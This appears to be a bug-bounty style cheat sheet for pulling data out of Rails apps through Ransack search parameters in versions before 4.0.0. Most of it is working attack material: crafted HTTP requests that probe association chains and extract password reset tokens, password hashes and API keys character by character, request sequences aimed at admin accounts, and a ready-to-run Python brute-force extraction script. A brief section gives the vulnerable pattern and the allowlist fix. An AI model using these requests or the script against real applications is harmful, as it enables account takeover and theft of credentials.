# Ransack ORM Data Exfiltration via Character-by-Character Brute Force

## Overview

Ransack (Rails) default config pre-4.0.0 exposes conditional query params → char-by-char extraction of arbitrary attributes on associated DB objects. When app passes unrestricted input to `Model.ransack(params[:q])`, attackers traverse associations via `*_start`, `*_cont`, `*_matches` to extract reset tokens, password hashes, API keys. Complexity: `M*N` — 32-char hex ≤512 requests. Fixed in Ransack 4.0.0 (explicit allowlists).

## Indicators of Vulnerability

- URL params: `?q[field_eq]=value`, `?q[field_cont]=value`, `?q[field_start]=value`
- HTML form inputs: `name="q[title_cont]"`, `name="q[name_eq]"`
- Search results change with conditional matchers (`_gt`, `_lt`, `_eq`, `_start`)
- Invalid association chains silently ignored (normal unfiltered results, no errors)
- Ransack < 4.0.0 with no explicit `ransackable_attributes`/`ransackable_associations`

## Exploitation

### 1. Confirm Ransack Processing User Input

```http
GET /api/v1/posts?q[created_at_gt]=2020-01-01 HTTP/1.1
Host: target.example.com

GET /api/v1/posts?q[id_gt]=0 HTTP/1.1
```

### 2. Probe Valid Association Chains

```http
# Valid chain + impossible value → EMPTY results (condition resolves, filters all):
GET /api/v1/posts?q[creator_recoveries_key_eq]=RANDOM_IMPOSSIBLE_VALUE HTTP/1.1
# → empty results

# Invalid chain → silently ignored, NORMAL results:
GET /api/v1/posts?q[nonExistent_recoveries_key_eq]=RANDOM_VALUE HTTP/1.1
# → normal unfiltered results

# Compare response sizes to determine which chains are valid
```

### 3. Identify Sensitive Traversable Attributes

```http
GET /api/v1/posts?q[user_email_start]=a HTTP/1.1
GET /api/v1/posts?q[author_name_start]=a HTTP/1.1
```

High-value attributes: `password_digest`, `encrypted_password`, `reset_password_token`, `confirmation_token`, `api_key`, `auth_token`, `session_token`, `otp_secret`, `email`, `phone`

### 4. Extract Char-by-Char

```http
GET /api/v1/posts?q[user_reset_password_token_start]=0 HTTP/1.1
# → empty (wrong)

GET /api/v1/posts?q[user_reset_password_token_start]=2 HTTP/1.1
# → results! First char = '2'

GET /api/v1/posts?q[user_reset_password_token_start]=2f HTTP/1.1
# → results! Prefix = '2f'
```

### 5. Target Specific Accounts

```http
GET /api/v1/resources?q[creator_roles_name_cont]=superadmin&q[creator_recoveries_key_start]=0 HTTP/1.1
# Role filter + token extraction — targets only admin accounts
```

### 6. LIKE Wildcards via `*_matches`

```http
GET /api/v1/resources?q[creator_recoveries_key_matches]=%253%25 HTTP/1.1
# Token contains '3' anywhere

GET /api/v1/resources?q[creator_recoveries_key_matches]=%251%254%257%25 HTTP/1.1
# Digits 1, 4, 7 in sequence
```

## Automated Extraction

```python
import requests
import string

def extract_value(base_url, param_name, charset=None, known_prefix=""):
    if charset is None:
        charset = string.ascii_lowercase + string.digits

    value = known_prefix
    while True:
        found = False
        for char in charset:
            guess = value + char
            params = {f"q[{param_name}_start]": guess}
            resp = requests.get(base_url, params=params)

            if has_results(resp):
                value = guess
                found = True
                print(f"Found: {value}")
                break

        if not found:
            break

    return value

def has_results(response):
    return "No results" not in response.text

token = extract_value(
    "https://target.example.com/api/v1/resources",
    "creator_recoveries_key",
    charset=string.ascii_lowercase + string.digits,
)
print(f"Extracted token: {token}")
```

## Vulnerable/Fixed Code Pattern

```ruby
# VULNERABLE:
def index
  @q = Post.ransack(params[:q])
  @posts = @q.result(distinct: true)
end

# FIXED:
class Post < ActiveRecord::Base
  def self.ransackable_attributes(auth_object = nil)
    ["title", "content"]
  end

  def self.ransackable_associations(auth_object = nil)
    []
  end
end
```

## Ransack Matcher Reference

```
*_eq        — equals
*_start     — starts with (key for char extraction)
*_end       — ends with
*_cont      — contains substring
*_matches   — SQL LIKE with % wildcards
*_gt / *_lt — greater/less than
*_in        — value in list
```

## Key Takeaways

- Ransack < 4.0.0 exposes all attributes/association chains by default — most devs never restrict
- Test `?q[attribute_start]=` — probe chains by comparing valid vs invalid chain responses
- P3 (boolean-blind extraction) → P1 if reset tokens/auth creds extractable for ATO
- Low complexity: `M*N` — 32-char hex ≤512 requests
- Fix: `ransackable_attributes`/`ransackable_associations` = empty arrays in base model; Ransack 4.0.0+ enforces by default
